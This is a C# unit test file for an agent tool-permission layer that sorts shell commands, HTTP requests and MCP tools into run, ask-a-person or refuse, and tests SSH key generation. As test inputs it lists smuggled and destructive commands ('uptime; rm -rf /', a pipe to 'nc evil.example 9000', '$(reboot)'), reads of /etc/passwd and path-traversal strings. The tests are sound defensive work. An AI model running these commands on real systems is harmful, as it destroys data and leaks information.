using MatAi.Core.Agents;
using MatAi.Core.Entities;

namespace MatAi.Tests;

/// <summary>The rules of the agents' tools (<see cref="ToolRules"/>): what runs without asking, what waits for a person, what is refused; and the SSH keys.</summary>
public sealed class AgentRulesTests
{
    private static Agent With(params string[] allowed) => new() { Name = "ops", AllowedCommands = string.Join('\n', allowed) };

    [Theory]
    [InlineData("uptime")]
    [InlineData("df -h")]
    [InlineData("docker ps -a")]
    [InlineData("systemctl status nginx")]
    [InlineData("  df    -h  ")]
    public void A_simple_command_on_the_list_runs_without_asking(string command)
    {
        var agent = With("uptime", "df -h", "docker ps*", "systemctl status *");

        Assert.Equal(ToolVerdict.Run, ToolRules.Command(agent, command).Verdict);
    }

    [Theory]
    [InlineData("free -m")]
    [InlineData("cat /etc/passwd")]
    [InlineData("uptimex")]
    public void A_command_that_is_not_on_the_list_waits(string command)
    {
        var decision = ToolRules.Command(With("uptime", "df -h"), command);

        Assert.Equal(ToolVerdict.Ask, decision.Verdict);
        Assert.Contains("not on the agent's list", decision.Reason, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("uptime; rm -rf /")]
    [InlineData("uptime && reboot")]
    [InlineData("uptime | tee /etc/motd")]
    [InlineData("uptime | nc evil.example 9000")]
    [InlineData("uptime > /etc/motd")]
    [InlineData("uptime < /dev/null")]
    [InlineData("uptime &")]
    [InlineData("uptime $(reboot)")]
    [InlineData("uptime \"$(reboot)\"")]
    [InlineData("uptime `reboot`")]
    [InlineData("uptime\nreboot")]
    public void A_redirection_a_substitution_or_a_chain_with_a_change_waits_even_when_the_list_matches(string command)
    {
        var decision = ToolRules.Command(With("uptime*", "*"), command);

        Assert.Equal(ToolVerdict.Ask, decision.Verdict);
    }

    [Theory]
    [InlineData("ss -tlnp | grep 22")]
    [InlineData("journalctl -u ssh --since '7 days ago' | grep -i failed | tail -n 50")]
    [InlineData("uptime && df -h; free -m")]
    [InlineData("cat /etc/os-release || uname -a")]
    [InlineData("grep 'a|b' /var/log/auth.log | wc -l")]
    public void A_pipe_or_chain_runs_when_every_part_is_on_the_list_and_none_changes_something(string command)
    {
        var agent = With([.. MatAi.Core.Automations.AutomationTemplates.AuditCommands]);

        Assert.Equal(ToolVerdict.Run, ToolRules.Command(agent, command).Verdict);
    }

    [Theory]
    [InlineData("ss -tlnp | grep 22 | xargs kill", "xargs")]
    [InlineData("uptime && reboot", "reboot")]
    [InlineData("df -h | sort | mail root", "mail")]
    [InlineData("ps aux | sort -o /etc/motd", "sort -o")]
    [InlineData("cat /etc/passwd | awk '{print $1}'", "awk")]
    public void A_pipe_with_a_part_that_changes_or_is_not_listed_waits_and_says_which(string command, string part)
    {
        var decision = ToolRules.Command(With([.. MatAi.Core.Automations.AutomationTemplates.AuditCommands]), command);

        Assert.Equal(ToolVerdict.Ask, decision.Verdict);
        Assert.Contains(part, decision.Reason, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("apt list --upgradable", ToolVerdict.Run)]
    [InlineData("apt-get -s upgrade", ToolVerdict.Run)]
    [InlineData("docker ps -a", ToolVerdict.Run)]
    [InlineData("find / -xdev -perm -4000 -type f", ToolVerdict.Run)]
    [InlineData("journalctl --vacuum-time=1d", ToolVerdict.Ask)]
    [InlineData("apt-get upgrade -y", ToolVerdict.Ask)]
    [InlineData("systemctl restart sshd", ToolVerdict.Ask)]
    [InlineData("find / -name '*.log' -delete", ToolVerdict.Ask)]
    [InlineData("docker rm -f web", ToolVerdict.Ask)]
    public void The_commands_of_a_security_audit_read_and_nothing_that_changes_runs(string command, ToolVerdict verdict)
    {
        Assert.Equal(verdict, ToolRules.Command(With([.. MatAi.Core.Automations.AutomationTemplates.AuditCommands]), command).Verdict);
    }

    [Fact]
    public void The_audit_list_fits_an_agent()
    {
        Assert.True(string.Join('\n', MatAi.Core.Automations.AutomationTemplates.AuditCommands).Length <= 4000);
    }

    [Theory]
    [InlineData("echo 'a;b'")]
    [InlineData("echo \"a | b\"")]
    [InlineData("grep 'x > y' /var/log/syslog")]
    public void Separators_inside_quotes_are_text(string command)
    {
        Assert.False(ToolRules.Chains(command));
        Assert.Equal(ToolVerdict.Run, ToolRules.Command(With("echo *", "grep *"), command).Verdict);
    }

    [Theory]
    [InlineData("rm -rf /tmp/x", "rm")]
    [InlineData("sudo ls", "sudo")]
    [InlineData("/usr/bin/rm x", "rm")]
    [InlineData("LANG=C rm x", "rm")]
    [InlineData("systemctl restart nginx", "systemctl restart")]
    [InlineData("docker rm -f web", "docker rm")]
    [InlineData("docker compose down", "docker compose")]
    [InlineData("git push --force", "git push")]
    [InlineData("find / -name x -delete", "find -delete")]
    [InlineData("mkfs.ext4 /dev/sdb", "mkfs.ext4")]
    [InlineData("kubectl delete pod web", "kubectl delete")]
    public void A_command_that_changes_something_is_found(string command, string program)
    {
        Assert.Equal(program, ToolRules.ChangesSomething(command));
    }

    [Theory]
    [InlineData("systemctl status nginx")]
    [InlineData("docker ps -a")]
    [InlineData("docker logs web")]
    [InlineData("git status")]
    [InlineData("ls -la /var")]
    [InlineData("journalctl -u nginx --since today")]
    public void A_command_that_only_looks_is_not_a_change(string command)
    {
        Assert.Null(ToolRules.ChangesSomething(command));
    }

    [Fact]
    public void A_change_runs_without_asking_only_when_the_list_names_it_exactly()
    {
        var agent = With("systemctl *", "docker *", "systemctl restart nginx");

        Assert.Equal(ToolVerdict.Run, ToolRules.Command(agent, "systemctl restart nginx").Verdict);
        Assert.Equal(ToolVerdict.Run, ToolRules.Command(agent, "systemctl status nginx").Verdict);
        // A pattern with * never lets a change through.
        var restart = ToolRules.Command(agent, "systemctl restart postgres");
        Assert.Equal(ToolVerdict.Ask, restart.Verdict);
        Assert.Contains("systemctl restart", restart.Reason, StringComparison.Ordinal);
        Assert.Equal(ToolVerdict.Ask, ToolRules.Command(agent, "docker rm -f web").Verdict);
    }

    [Fact]
    public void Ask_always_makes_every_tool_wait_also_a_read()
    {
        var agent = With("uptime");
        agent.AskAlways = true;

        Assert.Equal(ToolVerdict.Ask, ToolRules.Command(agent, "uptime").Verdict);
        Assert.Equal(ToolVerdict.Ask, ToolRules.ReadFile(agent, "/etc/os-release").Verdict);
        Assert.Equal(ToolVerdict.Ask, ToolRules.Http(agent, "https://api.example.com", "GET", "/status", out _).Verdict);
        Assert.Equal(ToolVerdict.Ask, ToolRules.Mcp(agent, "list_apps", new McpHints(true, false)).Verdict);
    }

    [Theory]
    [InlineData("")]
    [InlineData("   ")]
    [InlineData("ls \u0007")]
    public void An_empty_command_or_one_with_control_characters_is_refused(string command)
    {
        Assert.Equal(ToolVerdict.Refuse, ToolRules.Command(With("*"), command).Verdict);
    }

    [Fact]
    public void A_read_runs_without_asking()
    {
        Assert.Equal(ToolVerdict.Run, ToolRules.ReadFile(With(), "/etc/os-release").Verdict);
        Assert.Equal(ToolVerdict.Refuse, ToolRules.ReadFile(With(), "").Verdict);
    }

    [Theory]
    [InlineData("/status", "https://api.example.com/v1/status")]
    [InlineData("status?full=1", "https://api.example.com/v1/status?full=1")]
    [InlineData("/repos/a%20b", "https://api.example.com/v1/repos/a%20b")]
    [InlineData("", "https://api.example.com/v1/")]
    public void A_path_stays_under_the_base_address(string path, string expected)
    {
        Assert.Equal(expected, ToolRules.Resolve("https://api.example.com/v1", path)?.AbsoluteUri);
    }

    [Theory]
    [InlineData("https://evil.example.com/x")]
    [InlineData("//evil.example.com/x")]
    [InlineData("/../admin")]
    [InlineData("/a/../../admin")]
    [InlineData("/%2e%2e/admin")]
    [InlineData("/a%2fb")]
    [InlineData("\\evil")]
    public void A_path_that_would_leave_the_base_address_is_refused(string path)
    {
        Assert.Null(ToolRules.Resolve("https://api.example.com/v1", path));
        Assert.Equal(ToolVerdict.Refuse, ToolRules.Http(With("*"), "https://api.example.com/v1", "GET", path, out _).Verdict);
    }

    [Fact]
    public void An_http_read_runs_a_change_waits_unless_listed_and_a_delete_always_waits()
    {
        var agent = With("POST /v1/deploy", "DELETE /v1/cache");
        const string api = "https://api.example.com/v1";

        Assert.Equal(ToolVerdict.Run, ToolRules.Http(agent, api, "GET", "/status", out _).Verdict);
        Assert.Equal(ToolVerdict.Run, ToolRules.Http(agent, api, "head", "/status", out _).Verdict);
        Assert.Equal(ToolVerdict.Run, ToolRules.Http(agent, api, "POST", "/deploy", out _).Verdict);
        Assert.Equal(ToolVerdict.Ask, ToolRules.Http(agent, api, "PUT", "/deploy", out _).Verdict);
        Assert.Equal(ToolVerdict.Ask, ToolRules.Http(agent, api, "DELETE", "/cache", out _).Verdict);
        Assert.Equal(ToolVerdict.Refuse, ToolRules.Http(agent, api, "TRACE", "/status", out _).Verdict);
    }

    [Fact]
    public void An_mcp_tool_runs_by_what_its_server_says_and_the_list()
    {
        var agent = With("restart_app", "remove_app");

        Assert.Equal(ToolVerdict.Run, ToolRules.Mcp(agent, "list_apps", new McpHints(true, false)).Verdict);
        Assert.Equal(ToolVerdict.Ask, ToolRules.Mcp(agent, "remove_app", new McpHints(false, true)).Verdict);
        Assert.Equal(ToolVerdict.Run, ToolRules.Mcp(agent, "restart_app", new McpHints(null, null)).Verdict);
        Assert.Equal(ToolVerdict.Ask, ToolRules.Mcp(agent, "update_app", new McpHints(null, null)).Verdict);
    }

    [Theory]
    [InlineData("docker ps*", "docker ps -a", true)]
    [InlineData("docker ps*", "docker psql", true)]
    [InlineData("docker ps *", "docker ps", false)]
    [InlineData("df -h", "df -h /", false)]
    [InlineData("*", "anything", true)]
    [InlineData("a.b", "aXb", false)]
    public void A_pattern_matches_the_whole_line_and_star_is_any_text(string pattern, string line, bool matches)
    {
        Assert.Equal(matches, ToolRules.Matches(pattern, line));
    }

    [Fact]
    public void A_new_ed25519_key_is_one_ssh_reads_with_the_same_public_key_and_fingerprint()
    {
        var pair = SshKeys.Generate("matai:web-1");

        Assert.StartsWith("-----BEGIN OPENSSH PRIVATE KEY-----\n", pair.PrivateKey, StringComparison.Ordinal);
        Assert.StartsWith("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5", pair.PublicKey, StringComparison.Ordinal);
        Assert.EndsWith(" matai:web-1", pair.PublicKey, StringComparison.Ordinal);
        Assert.StartsWith("SHA256:", pair.Fingerprint, StringComparison.Ordinal);

        var (read, error) = SshKeys.Inspect(pair.PrivateKey, null, "matai:web-1");
        Assert.Null(error);
        Assert.Equal(pair.PublicKey, read!.PublicKey);
        Assert.Equal(pair.Fingerprint, read.Fingerprint);
        // Two keys are never the same.
        Assert.NotEqual(pair.PublicKey, SshKeys.Generate("matai:web-1").PublicKey);
    }

    [Fact]
    public void A_pasted_key_with_windows_line_ends_reads_and_a_text_that_is_no_key_does_not()
    {
        var pair = SshKeys.Generate("x");

        Assert.Null(SshKeys.Inspect("  " + pair.PrivateKey.Replace("\n", "\r\n") + "  ", null, "x").Error);
        Assert.NotNull(SshKeys.Inspect("hello", null, "x").Error);
        Assert.NotNull(SshKeys.Inspect("", null, "x").Error);
    }
}
